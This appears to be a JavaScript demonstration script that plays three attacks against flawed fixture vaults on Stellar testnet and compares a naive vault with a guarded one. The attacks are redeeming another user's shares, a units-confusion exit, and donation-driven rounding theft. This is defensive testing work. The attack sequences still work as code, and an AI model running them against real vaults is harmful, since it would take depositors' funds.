// The attacks, against Stellar TESTNET, with throwaway friendbot-funded keys.
// The web page and the command line both run exactly this file.
//
// Every number in a result is read from the ledger. Actors never pay fees (a
// separate account fee-bumps their transactions), so the change in an actor's
// balance is exactly what the vault took or paid.
import {
  Address,
  Asset,
  BASE_FEE,
  Keypair,
  Networks,
  Operation,
  SorobanDataBuilder,
  TransactionBuilder,
  nativeToScVal,
  rpc,
  scValToNative,
  xdr,
} from '@stellar/stellar-sdk';

export const PASSPHRASE = Networks.TESTNET;
export const EXPLORER = 'https://stellar.expert/explorer/testnet';
export const ASSET = Asset.native().contractId(PASSPHRASE);
export const XLM = 10_000_000n;
export const ERRORS = {
  901: 'SharePriceDecreased',
  902: 'ExchangeLossTooHigh',
  903: 'SharesTakenWithoutConsent',
  904: 'AssetsTakenWithoutConsent',
  905: 'UnaccountedShares',
};

export const server = new rpc.Server('https://soroban-testnet.stellar.org');

const address = (value) => new Address(value).toScVal();
const i128 = (value) => nativeToScVal(value, { type: 'i128' });
const u32 = (value) => nativeToScVal(value, { type: 'u32' });
const call = (contract, method, ...args) =>
  Operation.invokeContractFunction({ contract, function: method, args });
const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

export function formatXlm(stroops, { sign = false } = {}) {
  const value = BigInt(stroops);
  const abs = value < 0n ? -value : value;
  const fraction = String(abs % XLM).padStart(7, '0');
  const prefix = value < 0n ? '−' : sign && value > 0n ? '+' : '';
  return `${prefix}${abs / XLM}.${fraction}`;
}

export async function retry(label, attempt, times = 6) {
  for (let i = 1; ; i += 1) {
    try {
      return await attempt();
    } catch (error) {
      if (i === times) throw new Error(`${label}: ${error.message}`);
      await wait(1500 * i);
    }
  }
}

/** A new account with 10,000 test XLM from friendbot. */
export async function friendbot(label = 'account') {
  const keys = Keypair.random();
  const { friendbotUrl } = await server.getNetwork();
  await retry(`friendbot ${label}`, async () => {
    const response = await fetch(`${friendbotUrl}?addr=${encodeURIComponent(keys.publicKey())}`);
    if (!response.ok) throw new Error(`HTTP ${response.status}`);
  });
  return keys;
}

async function builder(source) {
  const account = await retry('load account', () => server.getAccount(source.publicKey()));
  return new TransactionBuilder(account, { fee: BASE_FEE, networkPassphrase: PASSPHRASE }).setTimeout(120);
}

async function simulate(source, operation) {
  const tx = (await builder(source)).addOperation(operation).build();
  const simulation = await retry('simulate', () => server.simulateTransaction(tx));
  if (rpc.Api.isSimulationError(simulation)) throw new Error(simulation.error);
  return { tx, simulation };
}

/**
 * A plain transaction's fee is 32 bits, which testnet storage rent for a wasm
 * upload can exceed. Such a transaction needs a fee bump, whose fee is 64 bits.
 */
function assemble(keys, tx, simulation) {
  if (BigInt(simulation.minResourceFee) + BigInt(BASE_FEE) <= 0xffff_ffffn) {
    return { inner: rpc.assembleTransaction(tx, simulation).build(), large: false };
  }
  const envelope = tx.toEnvelope();
  envelope.value.tx.ext = xdr.TransactionExt.sorobanData(simulation.transactionData.build());
  return { inner: TransactionBuilder.fromXdr(envelope.toXdr('base64'), PASSPHRASE), large: true };
}

async function submit(label, keys, inner, feePayer) {
  inner.sign(keys);
  let tx = inner;
  if (feePayer) {
    tx = TransactionBuilder.buildFeeBumpTransaction(feePayer, BASE_FEE, inner, PASSPHRASE);
    tx.sign(feePayer);
  }
  const sent = await retry(label, async () => {
    const response = await server.sendTransaction(tx);
    if (response.status === 'TRY_AGAIN_LATER') throw new Error('try again later');
    return response;
  });
  if (sent.status === 'ERROR') {
    throw new Error(`${label}: the network refused the transaction`);
  }
  for (;;) {
    await wait(1200);
    const result = await retry(label, () => server.getTransaction(sent.hash));
    if (result.status !== 'NOT_FOUND') return { hash: sent.hash, result };
  }
}

/** Sends an operation that is expected to succeed. */
export async function send(label, keys, operation, { feePayer, log } = {}) {
  const { tx, simulation } = await simulate(keys, operation);
  const { inner, large } = assemble(keys, tx, simulation);
  const { hash, result } = await submit(label, keys, inner, feePayer ?? (large ? keys : undefined));
  if (result.status !== 'SUCCESS') throw new Error(`${label}: ${result.status} (${hash})`);
  log?.({
    label,
    hash,
    status: 'SUCCESS',
    instructions: simulation.transactionData.build().resources.instructions,
  });
  return result.returnValue ? scValToNative(result.returnValue) : undefined;
}

/** Sends a classic (non-contract) operation. These are not simulated. */
export async function sendClassic(label, keys, operation) {
  const tx = (await builder(keys)).addOperation(operation).build();
  const { hash, result } = await submit(label, keys, tx);
  if (result.status !== 'SUCCESS') throw new Error(`${label}: ${result.status} (${hash})`);
}

/** Reads a view function without sending anything. */
export async function view(source, contract, method, ...args) {
  const { simulation } = await simulate(source, call(contract, method, ...args));
  return scValToNative(simulation.result.retval);
}

/** The authorization a source account gives for one call and its transfers. */
function authorization(contract, method, args, transfers) {
  const invocation = (target, name, callArgs, subInvocations) =>
    new xdr.SorobanAuthorizedInvocation({
      function: xdr.SorobanAuthorizedFunction.sorobanAuthorizedFunctionTypeContractFn(
        new xdr.InvokeContractArgs({
          contractAddress: new Address(target).toScAddress(),
          functionName: name,
          args: callArgs,
        }),
      ),
      subInvocations,
    });
  return new xdr.SorobanAuthorizationEntry({
    credentials: xdr.SorobanCredentials.sorobanCredentialsSourceAccount(),
    rootInvocation: invocation(
      contract,
      method,
      args,
      transfers.map(([from, to, amount]) =>
        invocation(ASSET, 'transfer', [address(from), address(to), i128(amount)], []),
      ),
    ),
  });
}

/** Finds the first contract error code anywhere in the diagnostic events. */
function contractErrorCode(node, seen = new Set()) {
  if (node === null || typeof node !== 'object' || seen.has(node)) return undefined;
  seen.add(node);
  if (typeof node.contractCode === 'number') return node.contractCode;
  for (const child of Object.values(node)) {
    const found = contractErrorCode(child, seen);
    if (found !== undefined) return found;
  }
  return undefined;
}

/**
 * Puts a call that the guard rejects on chain.
 *
 * Simulation refuses a failing call and so gives no footprint for it. It is
 * taken from `probe`: the same call with an amount that passes, which reads and
 * writes the same ledger entries.
 */
async function sendRejected(label, keys, { probe, contract, method, args, transfers = [] }, { feePayer, log }) {
  const { simulation } = await simulate(keys, probe);
  const data = simulation.transactionData.build();
  const { resources } = data;
  const sorobanData = new SorobanDataBuilder(data)
    .setResources(
      Math.ceil(resources.instructions * 1.5),
      Math.ceil(resources.diskReadBytes * 1.2) + 1000,
      Math.ceil(resources.writeBytes * 1.2) + 500,
    )
    .setResourceFee(BigInt(simulation.minResourceFee) * 3n)
    .build();
  const operation = Operation.invokeContractFunction({
    contract,
    function: method,
    args,
    auth: [authorization(contract, method, args, transfers)],
  });
  const tx = (await builder(keys)).addOperation(operation).setSorobanData(sorobanData).build();
  const { hash, result } = await submit(label, keys, tx, feePayer);
  const code = contractErrorCode(result.diagnosticEventsXdr);
  if (result.status !== 'FAILED' || !ERRORS[code]) {
    throw new Error(`${label}: expected a guard rejection, got ${result.status} code ${code} (${hash})`);
  }
  log?.({ label, hash, status: 'FAILED', error: `#${code} ${ERRORS[code]}` });
  return ERRORS[code];
}

/** Deploys a fixture vault over native XLM. */
export async function deployVault(deployer, wasmHash, offset, log, label) {
  return send(
    label,
    deployer,
    Operation.createCustomContract({
      address: new Address(deployer.publicKey()),
      wasmHash: hexToBytes(wasmHash),
      salt: crypto.getRandomValues(new Uint8Array(32)),
      constructorArgs: [address(ASSET), u32(offset)],
    }),
    { log },
  );
}

export const hexToBytes = (hex) => Uint8Array.from(hex.match(/../g), (byte) => parseInt(byte, 16));

// ---------------------------------------------------------------------------
// The scenarios. Each `run` plays one side, naive or guarded, on a fresh vault.

/** What `run` needs: named actors on one vault, and the calls they make. */
async function cast(names, { vault, payer, log }) {
  const keys = Object.fromEntries(
    await Promise.all(names.map(async (name) => [name, await friendbot(name)])),
  );
  const id = (name) => keys[name].publicKey();
  const options = { feePayer: payer, log };
  const invoke = (name, label, operation) => send(label, keys[name], operation, options);
  const wallet = (name) => view(payer, ASSET, 'balance', address(id(name)));
  const start = Object.fromEntries(
    await Promise.all(names.map(async (name) => [name, await wallet(name)])),
  );
  const self = (name) => address(id(name));
  const lab = {
    id,
    self,
    keys,
    options,
    invoke,
    deposit: (name, amount) => call(vault, 'deposit', i128(amount), self(name), self(name), self(name)),
    shares: (name) => view(payer, vault, 'balance', self(name)),
    vaultAssets: () => view(payer, ASSET, 'balance', address(vault)),
    /** How much the actor's balance changed since the start. */
    change: async (name) => (await wallet(name)) - start[name],
    /** Redeems everything the actor still holds, if anything. */
    async exit(name) {
      const shares = await lab.shares(name);
      if (shares > 0n) {
        await invoke(
          name,
          `${name} redeems what is left`,
          call(vault, 'redeem', i128(shares), self(name), self(name), self(name)),
        );
      }
    },
  };
  return lab;
}

async function unauthorizedRedeem({ vault, kind, payer, log }) {
  const lab = await cast(['alice', 'bob', 'mallory'], { vault, payer, log });
  await lab.invoke('alice', 'alice deposits 1000', lab.deposit('alice', 1000n * XLM));
  await lab.invoke('bob', 'bob deposits 1000', lab.deposit('bob', 1000n * XLM));

  const vaultBefore = await lab.vaultAssets();
  const shares = await lab.shares('alice');
  const args = (amount) => [
    lab.self('mallory'),
    i128(amount),
    lab.self('mallory'),
    lab.self('alice'),
  ];
  const label = "mallory calls express_redeem on alice's shares";
  let rejected = null;
  if (kind === 'naive') {
    await lab.invoke('mallory', label, call(vault, 'express_redeem', ...args(shares)));
  } else {
    rejected = await sendRejected(
      label,
      lab.keys.mallory,
      { probe: call(vault, 'express_redeem', ...args(0n)), contract: vault, method: 'express_redeem', args: args(shares) },
      lab.options,
    );
  }
  const vaultAfter = await lab.vaultAssets();
  await lab.exit('alice');
  return {
    rejected,
    values: {
      vaultBefore,
      vaultAfter,
      mallory: await lab.change('mallory'),
      alice: await lab.change('alice'),
    },
  };
}

async function unitsBug({ vault, kind, payer, log }) {
  const lab = await cast(['alice', 'bob', 'mallory'], { vault, payer, log });
  await lab.invoke('alice', 'alice deposits 1000', lab.deposit('alice', 1000n * XLM));
  await lab.invoke('bob', 'bob deposits 1000', lab.deposit('bob', 1000n * XLM));
  await lab.invoke('mallory', 'mallory deposits 2', lab.deposit('mallory', 2n * XLM));

  const vaultBefore = await lab.vaultAssets();
  const shares = await lab.shares('mallory');
  const args = (amount) => [lab.self('mallory'), i128(amount)];
  const label = 'mallory calls emergency_exit';
  let rejected = null;
  if (kind === 'naive') {
    await lab.invoke('mallory', label, call(vault, 'emergency_exit', ...args(shares)));
  } else {
    rejected = await sendRejected(
      label,
      lab.keys.mallory,
      { probe: call(vault, 'emergency_exit', ...args(0n)), contract: vault, method: 'emergency_exit', args: args(shares) },
      lab.options,
    );
  }
  const vaultAfter = await lab.vaultAssets();
  // Mallory's own exit (if the attack failed), then an honest depositor's.
  await lab.exit('mallory');
  await lab.exit('alice');
  return {
    rejected,
    values: {
      vaultBefore,
      vaultAfter,
      mallory: await lab.change('mallory'),
      alice: await lab.change('alice'),
    },
  };
}

async function rounding({ vault, kind, payer, log }) {
  const victims = ['carol', 'dave', 'erin'];
  const lab = await cast(['trudy', ...victims], { vault, payer, log });
  const price = 100n * XLM;
  const shares = 10n;
  const donation = (shares + 1n) * price - shares - 1n;
  const pays = 199n * XLM;

  await lab.invoke('trudy', 'trudy takes 10 shares', lab.deposit('trudy', shares));
  await lab.invoke(
    'trudy',
    'trudy sends assets straight to the vault',
    call(ASSET, 'transfer', lab.self('trudy'), address(vault), i128(donation)),
  );
  const vaultBefore = await lab.vaultAssets();
  let rejected = null;
  for (const name of victims) {
    const label = `${name} deposits 199`;
    if (kind === 'naive') {
      await lab.invoke(name, label, lab.deposit(name, pays));
    } else {
      rejected = await sendRejected(
        label,
        lab.keys[name],
        {
          // Two whole shares' worth: nothing is lost to rounding, so it passes.
          probe: lab.deposit(name, 2n * price),
          contract: vault,
          method: 'deposit',
          args: [i128(pays), lab.self(name), lab.self(name), lab.self(name)],
          transfers: [[lab.id(name), vault, pays]],
        },
        lab.options,
      );
    }
  }
  const vaultAfter = await lab.vaultAssets();
  await lab.exit('trudy');
  await lab.exit('erin');
  return {
    rejected,
    values: {
      vaultBefore,
      vaultAfter,
      trudy: await lab.change('trudy'),
      erin: await lab.change('erin'),
    },
  };
}

export const SCENARIOS = [
  {
    id: 'unauthorized-redeem',
    title: 'A withdraw path that never checks the caller',
    story:
      "Alice and Bob deposit 1000 each. Mallory, who has deposited nothing, calls express_redeem with Alice's shares.",
    offset: 3,
    run: unauthorizedRedeem,
    rows: [
      ['vaultBefore', 'XLM in the vault before the attack'],
      ['vaultAfter', 'XLM in the vault after the attack'],
      ['mallory', "Change in Mallory's wallet", true],
      ['alice', "Change in Alice's wallet after they exit", true],
    ],
  },
  {
    id: 'units-bug',
    title: 'A custom exit that uses shares as assets',
    story:
      'Alice and Bob deposit 1000 each, Mallory deposits 2 and calls emergency_exit with a correct signature.',
    offset: 3,
    run: unitsBug,
    rows: [
      ['vaultBefore', 'XLM in the vault before the attack'],
      ['vaultAfter', 'XLM in the vault after the attack'],
      ['mallory', "Change in Mallory's wallet", true],
      ['alice', "Change in Alice's wallet after they exit", true],
    ],
  },
  {
    id: 'rounding',
    title: 'Rounding loss at the default decimals offset of 0',
    story:
      'Library entry points only. Trudy raises the share price to 100 XLM, then three users deposit 199 each and get one share each.',
    offset: 0,
    run: rounding,
    rows: [
      ['vaultBefore', 'XLM in the vault before the deposits'],
      ['vaultAfter', 'XLM in the vault after the deposits'],
      ['trudy', "Change in Trudy's wallet after they exit", true],
      ['erin', "Change in Erin's wallet after they exit", true],
    ],
  },
];

/**
 * Plays one scenario on a fresh naive and a fresh guarded vault. `log(kind,
 * entry)` is called for every transaction.
 */
export async function runScenario(scenario, { wasm, payer, log = () => {} }) {
  const vaults = {};
  // One at a time: both deployments use the payer's sequence number.
  for (const kind of ['naive', 'guarded']) {
    vaults[kind] = await deployVault(
      payer,
      wasm[kind],
      scenario.offset,
      (entry) => log(kind, entry),
      `deploy a fresh ${kind} vault (offset ${scenario.offset})`,
    );
  }
  const [naive, guarded] = await Promise.all(
    ['naive', 'guarded'].map(async (kind) => ({
      vault: vaults[kind],
      ...(await scenario.run({
        vault: vaults[kind],
        kind,
        payer,
        log: (entry) => log(kind, entry),
      })),
    })),
  );
  return { naive, guarded };
}
